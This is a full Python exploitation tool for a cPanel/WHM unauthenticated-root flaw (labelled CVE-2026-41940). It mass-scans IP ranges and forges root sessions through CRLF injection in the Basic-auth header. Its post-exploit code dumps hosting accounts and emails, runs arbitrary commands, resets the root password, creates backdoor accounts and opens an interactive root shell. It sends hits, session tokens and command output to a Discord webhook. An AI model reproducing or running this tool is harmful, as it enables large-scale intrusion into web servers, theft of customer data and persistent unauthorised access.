#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
csnipe.py — CVE-2026-41940 — cPanel & WHM unauthenticated root (session-file CRLF injection)

One tool: subnet scan -> exploit -> verified -> post-exploit -> webhook.

  python3 csnipe.py -u 23.235.200.33:2087
  python3 csnipe.py -u 23.235.200.33:2087 --shell
  python3 csnipe.py -l ranges.txt --exploit --webhook https://discord.com/api/webhooks/x/y
  python3 csnipe.py -l 10.0.0.0/24 --ports 2087,2086,2083 --threads 40

Chain: canonical -> preauth session -> CRLF inject (no-ob cookie) -> do_token_denied
flush -> 3-proof verify (version, gethostname, fresh-socket replay) -> post-exploit.

Root cause: saveSession() runs filter_sessiondata() AFTER writing the session file, so
CRLF in the Basic-auth password lands verbatim. A cookie without the ",<obhex>" tail
disables Cpanel::Session::Encoder, so the CRLF survives as real newlines on disk.
do_token_denied re-parses the raw file (nocache=1) and promotes the injected keys into
the JSON cache; successful_internal_auth_with_timestamp then makes docheckpass_whostmgrd
skip /etc/shadow and return AUTH_OK.

requests + stdlib. Verified hits only.
"""

import argparse, asyncio, base64, ipaddress, json, os, queue, random, re
import signal, sqlite3, sys, threading, time
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import quote, unquote

import requests
import urllib3
urllib3.disable_warnings()

VERSION = "3.0"
CVE = "CVE-2026-41940"
INJECT_TOKEN = "/cpsess9999999999"
WHM_PORTS = {2087, 2086}
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36")
PATCHED = {"110": 97, "118": 63, "126": 54, "132": 29, "134": 20, "136": 5}

CL = dict(g="\033[92m", r="\033[0m", y="\033[93m", c="\033[96m", d="\033[90m",
          red="\033[91m", b="\033[1m")
COLOR = sys.stdout.isatty()
LK = threading.Lock()
STOP = threading.Event()
DB = None
DLK = threading.Lock()
CFG = None
TLS = threading.local()
EGRESS = ""
STATS = {"addr": 0, "open": 0, "cp": 0, "vuln": 0, "t0": time.time()}


def col(k):
    return "" if not COLOR else CL.get(k, "")


def out(tag, color, a, b=""):
    with LK:
        print(f"{col(color)}{tag}{col('r')} {str(a):<24} {col('d')}{b}{col('r')}", flush=True)


# ─────────────────────────────────────────────────────── state
def db_init(path):
    global DB
    DB = sqlite3.connect(path, check_same_thread=False)
    DB.execute("PRAGMA journal_mode=WAL")
    DB.execute("""CREATE TABLE IF NOT EXISTS seen(
        ip TEXT, port INT, state TEXT, version TEXT, token TEXT, ts REAL,
        PRIMARY KEY(ip,port))""")
    DB.commit()


def seen(ip, port):
    with DLK:
        r = DB.execute("SELECT state FROM seen WHERE ip=? AND port=?",
                       (ip, port)).fetchone()
    return bool(r and r[0] in ("vuln", "notcpanel"))


def mark(ip, port, state, version="", token=""):
    with DLK:
        DB.execute("INSERT OR REPLACE INTO seen VALUES(?,?,?,?,?,?)",
                   (ip, port, state, version, token, time.time()))
        DB.commit()


# ─────────────────────────────────────────────────────── http
def new_session():
    s = requests.Session()
    s.verify = False
    s.headers.update({"User-Agent": UA, "Accept": "*/*", "Connection": "close"})
    if CFG.proxy:
        s.proxies = {"http": CFG.proxy, "https": CFG.proxy}
    return s


def sess():
    s = getattr(TLS, "s", None)
    if s is None:
        s = TLS.s = new_session()
    return s


def req(ip, port, path, scheme="https", method="GET", headers=None, data=None,
        host_header=None, session=None, retries=None):
    """Returns a Response or None. Retries transport errors only."""
    url = f"{scheme}://{ip}:{port}{path}"
    h = {}
    if host_header:
        h["Host"] = host_header
    if headers:
        h.update(headers)
    s = session or sess()
    n = CFG.retries if retries is None else retries
    for attempt in range(n + 1):
        try:
            return s.request(method, url, headers=h, data=data,
                             timeout=CFG.timeout, allow_redirects=False)
        except Exception:
            if STOP.is_set():
                break
            time.sleep(0.35 * (attempt + 1) + random.random() * 0.3)
    return None


def body(r, n=4000):
    try:
        return (r.text or "")[:n]
    except Exception:
        return ""


def code(r):
    return getattr(r, "status_code", 0) or 0


def hosthdr(host, port):
    return host if port in (80, 443) else f"{host}:{port}"


def payload_b64():
    p = ("x\r\nhasroot=1\r\ntfa_verified=1\r\nuser=root\r\n"
         f"cp_security_token={INJECT_TOKEN}\r\n"
         f"successful_internal_auth_with_timestamp={int(time.time()) + 31536000}")
    return base64.b64encode(("root:" + p).encode()).decode()


def version_patched(v):
    m = re.match(r"11\.(\d+)\.(\d+)\.(\d+)", v or "")
    if not m:
        return None
    br, build = m.group(1), int(m.group(3))
    return build >= PATCHED[br] if br in PATCHED else None


# ─────────────────────────────────────────────────────── chain
def detect(ip, port, scheme):
    """Returns canonical host, or None when it is not cPanel."""
    r = req(ip, port, "/openid_connect/cpanelid", scheme)
    if r is None:
        return None
    if code(r) in (301, 302, 303, 307, 308):
        m = re.match(r"^https?://([^:/]+)", r.headers.get("Location", ""))
        if m:
            return m.group(1)
    if "cpsrvd" in (r.headers.get("Server") or "").lower():
        return ip
    if code(r) in (200, 401, 403, 404):
        r2 = req(ip, port, "/", scheme)
        low = body(r2).lower()
        if any(x in low for x in ("cpanel", "whm", "webhost manager", "cpsrvd")):
            return ip
    return None


def mint(ip, port, scheme, hh):
    """Stage 1 — preauth session. Returns (cookie_no_ob, cookie_with_ob)."""
    r = req(ip, port, "/login/?login_only=1", scheme, "POST",
            data={"user": "root", "pass": "wrong"}, host_header=hh)
    if r is None or code(r) not in (200, 401):
        return None, None
    raw = ""
    try:
        for sc in r.raw.headers.getlist("Set-Cookie"):
            m = re.search(r"whostmgrsession=([^;,\s]+)", sc)
            if m:
                raw = m.group(1)
                break
    except Exception:
        raw = ""
    if not raw:
        m = re.search(r"whostmgrsession=([^;,\s]+)", r.headers.get("Set-Cookie", ""))
        raw = m.group(1) if m else ""
    if not raw:
        return None, None

    decoded = unquote(raw)
    full = decoded if decoded.startswith(":") else ":" + decoded
    base = full.split(",")[0]
    if not base.startswith(":"):
        base = ":" + base
    # no-ob cookie disables the pass encoder -> CRLF survives on disk
    return f"whostmgrsession={quote(base, safe='~')}", f"whostmgrsession={quote(full, safe='~')}"


def inject(ip, port, scheme, hh, cookies):
    """Stage 2 — CRLF injection. Returns (token, status, working_cookie)."""
    auth = f"Basic {payload_b64()}"
    st = 0
    for ck in [c for c in cookies if c]:
        for path in ("/", "/login/"):
            r = req(ip, port, path, scheme, headers={
                "Authorization": auth, "Cookie": ck, "Accept": "text/html,*/*"},
                host_header=hh)
            if r is None:
                continue
            st = code(r)
            blob = (r.headers.get("Location", "") or "") + body(r)
            m = re.search(r"/cpsess(\d{6,12})", blob)
            if m:
                return f"/cpsess{m.group(1)}", st, ck
    return None, st, None


def gadget(ip, port, scheme, hh, ck):
    """Stage 3 — do_token_denied: raw file re-parsed (nocache=1) into the cache."""
    r = req(ip, port, "/scripts2/listaccts", scheme,
            headers={"Cookie": ck}, host_header=hh)
    return code(r)


def api(ip, port, scheme, hh, ck, token, fn, params=None, session=None):
    qs = "api.version=1"
    for k, v in (params or {}).items():
        qs += f"&{quote(str(k))}={quote(str(v))}"
    return req(ip, port, f"{token}/json-api/{fn}?{qs}", scheme,
               headers={"Cookie": ck}, host_header=hh, session=session)


def verify(ip, port, scheme, hh, ck, tokens):
    """Stage 4 — version 200 + gethostname 200 + replay on a brand-new socket."""
    for tok in tokens:
        r = api(ip, port, scheme, hh, ck, tok, "version")
        if r is None or code(r) != 200 or '"version"' not in body(r):
            continue
        g = api(ip, port, scheme, hh, ck, tok, "gethostname")
        if g is None or code(g) != 200:
            continue
        fresh = new_session()
        try:
            r2 = api(ip, port, scheme, hh, ck, tok, "version", session=fresh)
            if r2 is None or code(r2) != 200:
                continue
        finally:
            fresh.close()
        m = re.search(r'"version"\s*:\s*"([^"]+)"', body(r))
        try:
            hn = json.loads(body(g, 2000)).get("data") or "?"
        except Exception:
            hn = "?"
        return {"token": tok, "version": m.group(1) if m else "?",
                "hostname": str(hn), "evidence": body(r, 300)}
    return None


def exploit(ip, port, verbose=True):
    """Full chain. Returns dict on verified root/user access, else None."""
    scheme = "https" if port in WHM_PORTS or port == 2083 else "http"
    canon = detect(ip, port, scheme)
    if not canon:
        return None
    hh = hosthdr(canon, port)
    if verbose:
        out("[*]", "d", f"{ip}:{port}", f"cPanel @ {canon}")

    noob, withob = mint(ip, port, scheme, hh)
    if not noob:
        return {"state": "fail", "reason": "no session"}
    token, st2, ck = inject(ip, port, scheme, hh, [noob, withob])
    if not token:
        return {"state": "fail", "reason": f"inject {st2}"}
    gadget(ip, port, scheme, hh, ck)
    ok = verify(ip, port, scheme, hh, ck, [token, INJECT_TOKEN])
    if not ok:
        return {"state": "fail", "reason": "auth did not land"}
    return {"state": "vuln", "scheme": scheme, "canonical": canon, "cookie": ck,
            "token": ok["token"], "version": ok["version"],
            "hostname": ok["hostname"], "evidence": ok["evidence"],
            "root": port in WHM_PORTS}


# ─────────────────────────────────────────────────────── post-exploit
def post(d):
    ip, port, scheme = d["ip"], d["port"], d["scheme"]
    hh, ck, tok = hosthdr(d["canonical"], port), d["cookie"], d["token"]
    res = {"accounts": [], "actions": {}}

    r = api(ip, port, scheme, hh, ck, tok, "listaccts",
            {"search": "", "searchtype": "user"})
    if r is not None and code(r) == 200:
        try:
            accts = (json.loads(body(r, 400000)).get("data") or {}).get("acct") or []
            res["accounts"] = [{"user": a.get("user"), "domain": a.get("domain"),
                                "email": a.get("email"),
                                "suspended": a.get("suspended")} for a in accts]
        except Exception:
            pass

    if CFG.cmd:
        r = api(ip, port, scheme, hh, ck, tok, "scripts/exec", {"command": CFG.cmd})
        txt = ""
        try:
            txt = (json.loads(body(r)).get("data") or {}).get("output") or ""
        except Exception:
            txt = body(r, 1200)
        if not txt or "License" in txt:
            for ep in (f"{tok}/execute/Exec/exec?command={quote(CFG.cmd)}",
                       f"{tok}/json-api/cpanel?cpanel_jsonapi_module=Exec"
                       f"&cpanel_jsonapi_func=exec&command={quote(CFG.cmd)}"):
                r2 = req(ip, port, ep, scheme, headers={"Cookie": ck}, host_header=hh)
                if r2 is not None and code(r2) == 200 and "License" not in body(r2):
                    txt = body(r2, 4000)
                    break
        res["actions"]["cmd"] = txt

    if CFG.passwd:
        r = api(ip, port, scheme, hh, ck, tok, "passwd",
                {"user": "root", "password": CFG.passwd})
        res["actions"]["passwd"] = code(r)

    if CFG.backdoor:
        u, _, pw = CFG.backdoor.partition(":")
        r = api(ip, port, scheme, hh, ck, tok, "createacct",
                {"username": u, "domain": CFG.domain or f"{u}.local",
                 "password": pw or "P@ss2026!", "plan": "default"})
        res["actions"]["backdoor"] = code(r)
    return res


def save_artifact(d):
    if not CFG.outdir:
        return None
    os.makedirs(CFG.outdir, exist_ok=True)
    p = os.path.join(CFG.outdir, f"{d['ip']}_{d['port']}.json")
    with open(p, "w") as f:
        json.dump({k: v for k, v in d.items() if k != "cookie"}, f, indent=2)
    return p


# ─────────────────────────────────────────────────────── webhook
class Hook:
    def __init__(self, url):
        self.url = url
        self.q = queue.Queue()
        self.sent = set()
        self.lk = threading.Lock()
        if url:
            for _ in range(max(1, CFG.webhook_threads)):
                threading.Thread(target=self._run, daemon=True).start()

    def send(self, d):
        if self.url:
            self.q.put(d)

    def _run(self):
        while True:
            d = self.q.get()
            try:
                self._post(d)
            except Exception:
                pass
            finally:
                self.q.task_done()

    def _post(self, d):
        key = f"{d['ip']}:{d['port']}"
        with self.lk:
            if key in self.sent:
                return
        ip, port = d["ip"], d["port"]
        url = f"{d['scheme']}://{ip}:{port}"
        apiurl = f"{url}{d['token']}/json-api/version"
        p = version_patched(d["version"])
        badge = ("UNPATCHED BUILD" if p is False
                 else "ABOVE ADVISORY" if p is True else "BUILD UNKNOWN")
        accts = (d.get("post") or {}).get("accounts") or []
        fields = [
            {"name": "Target", "value": f"`{url}`", "inline": False},
            {"name": "Version", "value": f"{d['version']} — {badge}", "inline": True},
            {"name": "Hostname", "value": d.get("hostname") or "?", "inline": True},
            {"name": "Token", "value": f"`{d['token']}`", "inline": True},
            {"name": "Accounts", "value": str(len(accts)), "inline": True},
            {"name": "Egress", "value": EGRESS or "?", "inline": True},
            {"name": "API", "value": f"`{apiurl}`", "inline": False},
        ]
        if accts[:6]:
            fields.append({"name": "First accounts",
                           "value": "`" + ", ".join(a["user"] or "?" for a in accts[:6]) + "`",
                           "inline": False})
        cmd = (d.get("post") or {}).get("actions", {}).get("cmd")
        if cmd:
            fields.append({"name": f"cmd: {CFG.cmd}",
                           "value": "```" + str(cmd)[:900] + "```", "inline": False})
        payload = {"username": "csnipe", "embeds": [{
            "title": f"cPanel WHM {'ROOT' if d['root'] else 'USER'} — {ip}:{port}",
            "url": apiurl,
            "color": 0x00FF88 if d["root"] else 0x3BA55D,
            "description": (f"**{CVE}** — verified unauthenticated "
                            f"{'root WHM' if d['root'] else 'panel'} access\n"
                            "Confirmed: version + gethostname + fresh-socket replay."),
            "fields": fields,
            "footer": {"text": "csnipe.py — hijack: csnipe.py -u <target> --shell"},
            "timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        }]}
        for n in range(4):
            try:
                r = requests.post(self.url, json=payload, timeout=10)
                if r.status_code in (200, 204):
                    with self.lk:
                        self.sent.add(key)
                    return
                if r.status_code == 429:
                    time.sleep(2 + n * 3)
                    continue
                time.sleep(1 + n)
            except Exception:
                time.sleep(1 + n)
        time.sleep(0.25)


# ─────────────────────────────────────────────────────── shell
def sh_api(d, fn, params=None):
    r = api(d["ip"], d["port"], d["scheme"], hosthdr(d["canonical"], d["port"]),
            d["cookie"], d["token"], fn, params)
    try:
        return code(r), json.loads(body(r, 400000))
    except Exception:
        return code(r), body(r, 3000)


def shell(d):
    ip, port, tok = d["ip"], d["port"], d["token"]
    name = d.get("hostname") or ip
    print(f"\n{col('c')}{col('b')}{'═'*60}{col('r')}")
    print(f"{col('b')}  WHM shell — {name}:{port}{col('r')}  {col('d')}v{d['version']}{col('r')}")
    print(f"{col('d')}  root via CRLF bypass · 'help' · 'exit'{col('r')}")
    print(f"{col('c')}{col('b')}{'═'*60}{col('r')}\n")
    while True:
        try:
            line = input(f"{col('b')}whm{col('r')}@{col('c')}{name}{col('r')}» ").strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return
        if not line:
            continue
        cmd, _, arg = line.partition(" ")
        cmd = cmd.lower()
        if cmd in ("exit", "quit", "q"):
            return
        if cmd == "help":
            print("  id hostname version info accounts | cat <p> ls [d] | exec <c> "
                  "passwd <p> addadmin <u> <p> | api <ep> [k=v]")
        elif cmd in ("id", "whoami"):
            print(f"  uid=0(root) gid=0(root) groups=0(root)\n  host {name}")
        elif cmd == "hostname":
            print("  " + name)
        elif cmd == "version":
            print("  " + d["version"])
        elif cmd == "info":
            for ep in ("gethostname", "loadavg", "getdiskinfo", "getmysqlhost"):
                st, j = sh_api(d, ep)
                print(f"  {col('d')}{ep}{col('r')} {st} {json.dumps(j)[:180] if isinstance(j, dict) else str(j)[:180]}")
        elif cmd == "accounts":
            st, j = sh_api(d, "listaccts", {"search": "", "searchtype": "user"})
            for a in ((j.get("data") or {}).get("acct") or []) if isinstance(j, dict) else []:
                print(f"  {col('g')}{a.get('user','?'):<18}{col('r')} {a.get('domain','?'):<32} {a.get('email','?')}")
        elif cmd == "cat" and arg:
            for ep in (f"{tok}/execute/Fileman/get_file_content?dir=%2F&file={quote(arg.lstrip('/'))}",
                       f"{tok}/json-api/cpanel?cpanel_jsonapi_module=Fileman&cpanel_jsonapi_func=viewfile&dir=/&file={quote(arg)}"):
                r = req(ip, port, ep, d["scheme"], headers={"Cookie": d["cookie"]},
                        host_header=hosthdr(d["canonical"], port))
                if r is not None and code(r) == 200 and len(body(r)) > 3:
                    print(body(r, 4000))
                    break
            else:
                print(f"  {col('d')}unreadable{col('r')}")
        elif cmd == "ls":
            st, j = sh_api(d, "cpanel", {"cpanel_jsonapi_module": "Fileman",
                                         "cpanel_jsonapi_func": "listfiles",
                                         "dir": arg or "/"})
            for f in (j.get("cpanelresult") or {}).get("data", []) if isinstance(j, dict) else []:
                print(f"  {'d' if f.get('type') == 'dir' else '-'} {f.get('file')}")
        elif cmd == "exec" and arg:
            print("  " + str((sh_api(d, "scripts/exec", {"command": arg})[1].get("data") or {}).get("output", "")))
        elif cmd == "passwd" and arg:
            print("  HTTP", sh_api(d, "passwd", {"user": "root", "password": arg})[0])
        elif cmd == "addadmin" and arg:
            u, _, pw = arg.partition(":")
            print("  HTTP", sh_api(d, "createacct", {"username": u, "domain": f"{u}.local",
                                                     "password": pw or "P@ss2026!",
                                                     "plan": "default"})[0])
        elif cmd == "api" and arg:
            p = arg.split(None, 1)
            params = dict(kv.split("=", 1) for kv in p[1].split() if "=" in kv) if len(p) > 1 else {}
            st, j = sh_api(d, p[0], params)
            print(f"  HTTP {st}\n{json.dumps(j, indent=2)[:1500] if isinstance(j, dict) else str(j)[:1500]}")
        else:
            print("  " + str((sh_api(d, "scripts/exec", {"command": line})[1].get("data") or {}).get("output", "")))


# ─────────────────────────────────────────────────────── scan
def expand(path, cap, max_addrs):
    nets, addrs = 0, []
    for raw in open(path):
        line = raw.split("#")[0].strip()
        if not line:
            continue
        if "/" not in line:
            line += "/32"
        try:
            net = ipaddress.ip_network(line, strict=False)
        except ValueError:
            out("[!]", "red", "bad target", line)
            continue
        nets += 1
        if net.num_addresses <= 2:
            addrs.append(str(net.network_address))
            continue
        for i, ip in enumerate(net.hosts()):
            if cap and i >= cap:
                out("[!]", "y", "capped", f"{line} @ {cap}")
                break
            if len(addrs) >= max_addrs:
                out("[!]", "y", "max addrs", str(max_addrs))
                return nets, addrs
            addrs.append(str(ip))
    return nets, addrs


async def _tcp(ip, port, sem, hits):
    async with sem:
        try:
            _, w = await asyncio.wait_for(asyncio.open_connection(ip, port), CFG.conn_timeout)
            w.close()
            hits.append((ip, port))
        except Exception:
            pass


async def portscan(addrs, ports):
    hits, sem = [], asyncio.Semaphore(CFG.conc)
    for i in range(0, len(addrs), 4000):
        chunk = addrs[i:i + 4000]
        await asyncio.gather(*(_tcp(ip, p, sem, hits) for ip in chunk for p in ports))
        with LK:
            print(f"{col('d')}  … {min(i+4000, len(addrs))}/{len(addrs)} · "
                  f"{len(hits)} open{col('r')}", end="\r", flush=True)
    print()
    return hits


def report(d, path_a, path_b, path_j):
    ip, port = d["ip"], d["port"]
    with LK:
        STATS["vuln"] += 1
    url = f"{d['scheme']}://{ip}:{port}"
    path_a.write(url + "\n")
    path_b.write(ip + "\n")
    tag = "ROOT" if d["root"] else "USER"
    out("[+]", "g", f"{ip}:{port}", f"{tag} {d['version']} {d['token']}")
    if path_j:
        path_j.write(json.dumps({k: v for k, v in d.items() if k != "cookie"}) + "\n")


# ─────────────────────────────────────────────────────── main
def banner():
    print(f"""{col('c')}{col('b')}
   ___ _ ____
  / __(_)  _ \\
 | |  _| |_) |   {col('r')}{col('b')}{CVE}{col('r')}{col('c')}
 | | | |  __/    cPanel & WHM unauthenticated root
 |_| |_|_|       CRLF injection · 3-proof verify
{col('r')}""")


def cli():
    ap = argparse.ArgumentParser(
        description=f"csnipe — {CVE} cPanel/WHM scanner + exploit",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
examples:
  csnipe.py -u 23.235.200.33:2087
  csnipe.py -u 23.235.200.33:2087 --shell
  csnipe.py -u 23.235.200.33:2087 --cmd "id;uname -a" --exploit
  csnipe.py -l ranges.txt --webhook $URL --exploit --outdir loot
  csnipe.py -l 10.0.0.0/24 --ports 2087,2086,2083,2082 --threads 40
        """)
    t = ap.add_argument_group("target")
    t.add_argument("-u", "--url", help="single target host[:port] or URL")
    t.add_argument("-l", "--list", help="file of CIDRs / IPs / host:port")

    s = ap.add_argument_group("scan")
    s.add_argument("--ports", default="2087,2086")
    s.add_argument("--threads", type=int, default=60, help="HTTP workers")
    s.add_argument("--conc", type=int, default=1500, help="TCP connect concurrency")
    s.add_argument("--conn-timeout", type=float, default=3.0)
    s.add_argument("--timeout", type=float, default=12)
    s.add_argument("--retries", type=int, default=2)
    s.add_argument("--cap", type=int, default=0, help="max addrs per network")
    s.add_argument("--max-addrs", type=int, default=2_000_000)
    s.add_argument("--proxy", default="")
    s.add_argument("--force", action="store_true", help="ignore resume state")

    p = ap.add_argument_group("post-exploit")
    p.add_argument("--exploit", action="store_true", help="dump accounts")
    p.add_argument("--cmd", default="")
    p.add_argument("--passwd", default="")
    p.add_argument("--backdoor", metavar="USER:PASS")
    p.add_argument("--domain", default="", help="domain for --backdoor")
    p.add_argument("--shell", action="store_true", help="interactive shell (single target)")

    o = ap.add_argument_group("output")
    o.add_argument("--webhook", default="")
    o.add_argument("--webhook-threads", type=int, default=2)
    o.add_argument("--jsonl", default="")
    o.add_argument("--outdir", default="", help="per-host JSON artifacts")
    o.add_argument("--state", default="csnipe_state.db")
    o.add_argument("--no-color", action="store_true")
    return ap.parse_args()


def main():
    global CFG, COLOR, EGRESS
    CFG = cli()
    if CFG.no_color:
        COLOR = False
    if not CFG.url and not CFG.list:
        sys.exit("need -u or -l (--help)")
    signal.signal(signal.SIGINT, lambda *_: STOP.set())
    db_init(CFG.state)
    hook = Hook(CFG.webhook)

    ports = [int(p) for p in CFG.ports.split(",") if p.strip().isdigit()]
    if not ports:
        sys.exit("no valid ports")

    if CFG.webhook:
        try:
            requests.post(CFG.webhook, json={"content": "csnipe online"}, timeout=8)
            out("[*]", "g", "webhook", "verified")
        except Exception as e:
            out("[!]", "red", "webhook", type(e).__name__)

    try:
        EGRESS = requests.get("https://api.ipify.org", timeout=6).text.strip()
    except Exception:
        EGRESS = ""

    # ── single target ──────────────────────────────────────
    if CFG.url:
        host, _, ps = CFG.url.replace("https://", "").replace("http://", "").partition(":")
        port = int(ps) if ps.isdigit() else (2086 if CFG.url.startswith("http://") else 2087)
        banner()
        d = exploit(host, port)
        if not d:
            out("[-]", "d", f"{host}:{port}", "not cPanel / unreachable")
            return 1
        if d["state"] != "vuln":
            out("[-]", "y", f"{host}:{port}", d.get("reason", "fail"))
            return 1
        d.update(ip=host, port=port)
        p = version_patched(d["version"])
        note = (" — unpatched" if p is False else " — above advisory" if p is True else "")
        print(f"\n{col('g')}{col('b')}[PWND]{col('r')} root WHM{col('r')}{note}")
        print(f"  version  {d['version']}\n  hostname {d['hostname']}"
              f"\n  token    {d['token']}"
              f"\n  api      {d['scheme']}://{host}:{port}{d['token']}/json-api/version\n")
        if CFG.exploit or CFG.cmd or CFG.passwd or CFG.backdoor:
            d["post"] = post(d)
            for a in d["post"]["accounts"][:50]:
                print(f"  {a['user']:<18} {a['domain']:<32} {a['email']}")
            cmd = d["post"]["actions"].get("cmd")
            if cmd:
                print(f"\n{col('g')}{cmd}{col('r')}")
            art = save_artifact(d)
            if art:
                print(f"\n  saved {art}")
        hook.send(d)
        if CFG.shell:
            shell(d)
        return 0

    # ── scan ───────────────────────────────────────────────
    if not os.path.exists(CFG.list):
        sys.exit(f"no such file: {CFG.list}")
    banner()
    nets, addrs = expand(CFG.list, CFG.cap, CFG.max_addrs)
    out("[*]", "c", "targets", f"{nets} nets / {len(addrs)} addrs")
    out("[*]", "c", "ports", ",".join(map(str, ports)))
    out("[*]", "c", "egress", EGRESS or "?")

    hits = asyncio.run(portscan(addrs, ports))
    out("[*]", "c", "open", str(len(hits)))
    todo = hits if CFG.force else [(i, p) for i, p in hits if not seen(i, p)]
    out("[*]", "c", "queue", f"{len(todo)} to test")

    fa = open("vuln.txt", "a", buffering=1)
    fb = open("vuln_ips.txt", "a", buffering=1)
    fj = open(CFG.jsonl, "a", buffering=1) if CFG.jsonl else None

    def work(item):
        ip, port = item
        if STOP.is_set():
            return
        try:
            d = exploit(ip, port, verbose=False)
        except Exception as e:
            d = {"state": "fail", "reason": type(e).__name__}
        if not d:
            mark(ip, port, "notcpanel")
            return
        mark(ip, port, d["state"], d.get("version", ""), d.get("token", ""))
        if d["state"] != "vuln":
            out("[-]", "y", f"{ip}:{port}", d.get("reason", "fail"))
            return
        d.update(ip=ip, port=port)
        with LK:
            STATS["cp"] += 1
        if CFG.exploit or CFG.cmd or CFG.passwd or CFG.backdoor:
            d["post"] = post(d)
            if d["post"]["accounts"]:
                out("[*]", "c", f"{ip}:{port}", f"{len(d['post']['accounts'])} accounts")
            save_artifact(d)
        report(d, fa, fb, fj)
        hook.send(d)

    try:
        with ThreadPoolExecutor(max_workers=CFG.threads) as ex:
            list(ex.map(work, todo))
    finally:
        fa.close()
        fb.close()
        if fj:
            fj.close()

    el = time.time() - STATS["t0"]
    print(f"\n{col('g')}{'='*64}{col('r')}")
    print(f"  {STATS['vuln']} verified · {STATS['cp']} cPanel · {len(hits)} open · "
          f"{len(addrs)} addrs · {el:.0f}s")
    if STATS["vuln"]:
        print("  hits   -> vuln.txt / vuln_ips.txt" + (f" / {CFG.jsonl}" if CFG.jsonl else ""))
        print("  hijack -> python3 csnipe.py -u <host:port> --shell")
    print(f"{col('g')}{'='*64}{col('r')}")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print()
        sys.exit(130)
